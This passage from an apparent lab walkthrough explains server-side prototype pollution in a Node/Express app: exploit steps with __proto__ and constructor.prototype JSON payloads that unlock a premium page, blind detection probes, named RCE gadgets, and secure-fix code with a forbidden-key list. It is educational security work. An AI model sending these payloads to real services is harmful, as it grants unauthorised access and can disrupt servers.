  `defaultsDeep`, `set`, `zipObjectDeep`), jQuery `$.extend(true, ...)`, `hoek`,
  `minimist`, `set-value`, `dot-prop` and others.
- **Checks that read inherited properties:** `if (user.isAdmin)`,
  `options.debug`, `config.allowUnsafe`. When the property isn't set, the
  code assumes "undefined means false", which pollution turns into true.
- **Plain objects used as dictionaries:** `const cache = {}`, then
  `cache[userInput]`. User-chosen keys can reach the prototype.

### 5. How it's exploited

<details>
<summary>Spoiler: the exploit</summary>

1. Log in and open **Settings**. Save once with Burp running: it's
   `POST /settings` with a JSON body like `{"theme":"dark","language":"fr","notifications":true}`.
2. Visit `/premium`: *"This page is for accounts with isPremium set"*. So the
   check reads a property called `isPremium` that your account doesn't have.
3. In Repeater, send:

   ```json
   {"__proto__": {"isPremium": true}}
   ```

   The response looks completely normal: the pollution isn't in your settings.
4. Open `/premium` again: it's open, and shows the flag.
5. Log in as **another user** and open `/premium`: it's open for them too, though
   they never sent anything. That's the "global" part.
6. Also try `{"constructor": {"prototype": {"isPremium": true}}}` after cleaning
   up on the challenges page.

**Detecting it blind** on a real target: pollute something harmless that changes
visible behaviour. PortSwigger's research uses
`{"__proto__":{"json spaces":10}}`, which makes Express indent its JSON
responses, or the `status` property, which changes error status codes.
Burp's **Server-Side Prototype Pollution Scanner** extension automates this.
(Those probes use numbers, so this lab's guard, which only allows
`true`/`false`, quietly drops them here.)

</details>

### 6. Impact

- **Privilege escalation** (this lab): any check of an unset property can be
  switched on: admin flags, feature flags, "verified" flags.
- **Denial of service:** overwriting things the server relies on, like
  `toString` or common option names, can break every request until restart.
  (The lab guard blocks overwriting built-ins, but polluting a boolean such as
  `secure` can still change how the app behaves. Use the cleanup button if
  something odd happens.)
- **Remote code execution:** libraries that read options from plain objects
  become "gadgets". Polluting EJS's `outputFunctionName` or `escapeFunction`
  (fixed in recent EJS), `child_process`'s `shell` or `NODE_OPTIONS`, or
  Handlebars/Pug options has turned pollution into RCE in real bug reports.
  This lab's guard allows only `true`/`false` on `Object.prototype`, because every
  known RCE gadget needs a string, array or function.
- **In the browser** (client-side pollution), the same bug leads to XSS
  through gadgets in front-end libraries.

### 7. The fix

```js
// SECURE
const ALLOWED_SETTINGS = {
  theme: ['light', 'dark', 'cobweb'],
  language: ['en', 'fr', 'es'],
  notifications: [true, false],
};
const FORBIDDEN_KEYS = ['__proto__', 'constructor', 'prototype'];

function applySettingsSafely(stored, incoming) {
  const settings = Object.create(null);
  // ... copy valid stored values
  for (const key of Object.keys(incoming)) {
    if (FORBIDDEN_KEYS.includes(key)) return { error: `"${key}" is not allowed.` };
    if (!Object.hasOwn(ALLOWED_SETTINGS, key)) return { error: `Unknown setting "${key}".` };
    if (!ALLOWED_SETTINGS[key].includes(incoming[key])) return { error: '...' };
    settings[key] = incoming[key];
  }
  return { settings };
}
```

```js
// SECURE: the check ignores inherited properties
isPremium = Object.hasOwn(account, 'isPremium') && account.isPremium === true;
```

Four layers, each enough on its own against this exploit:

1. **Allowlist of settings and values.** There are only three settings, so
   only three keys and their known values are accepted. No merge is needed at all.
2. **Dangerous keys are rejected** by name, including `constructor` and
   `prototype`, not just `__proto__`.
3. **`Object.create(null)`** creates an object with **no prototype**. On such
   an object, `__proto__` is just an ordinary property name, with nothing
   shared behind it to pollute.
4. **`Object.hasOwn`** in the premium check only counts the account's *own*
   property. That matters because switching to secure mode doesn't remove
   pollution that already happened: the merge stops new pollution, and the check
   ignores the old.

**Why it blocks the attack:** `{"__proto__": ...}` and
`{"constructor": ...}` get a 400 before anything is merged. Even with
`isPremium` still on `Object.prototype` from earlier, `/premium` stays closed.

### 8. Fixing it in production

- **Validate input against a schema** (zod, Joi, Ajv with
  `additionalProperties: false`) and copy only known fields. That removes the
  need for a generic merge in most code.
- **If you must merge,** use a maintained library version that skips
  `__proto__`, `constructor` and `prototype`, or write the merge to skip those
  keys **and** only recurse into own properties (`Object.hasOwn(target, key)`).
- **Use `Map`** for dictionaries with user-controlled keys, or
  `Object.create(null)` objects.
- **Read only own properties for security decisions:** `Object.hasOwn(obj, 'isAdmin')`,
  or give every flag an explicit default (`isAdmin: false`) so nothing is
  inherited.
- **Freeze the prototype** at startup: `Object.freeze(Object.prototype)`. Then
  pollution silently fails (or throws in strict mode). Test it first: a few old
  libraries break. Node's `--disable-proto=delete` flag removes the
  `__proto__` accessor entirely (but `constructor.prototype` still works).
- **Keep dependencies updated** (`npm audit`): many pollution bugs are in libraries.
- **Test it** with Burp's Server-Side Prototype Pollution Scanner, and with
  harmless probes like `json spaces`, on every endpoint that accepts JSON or
  nested query strings.
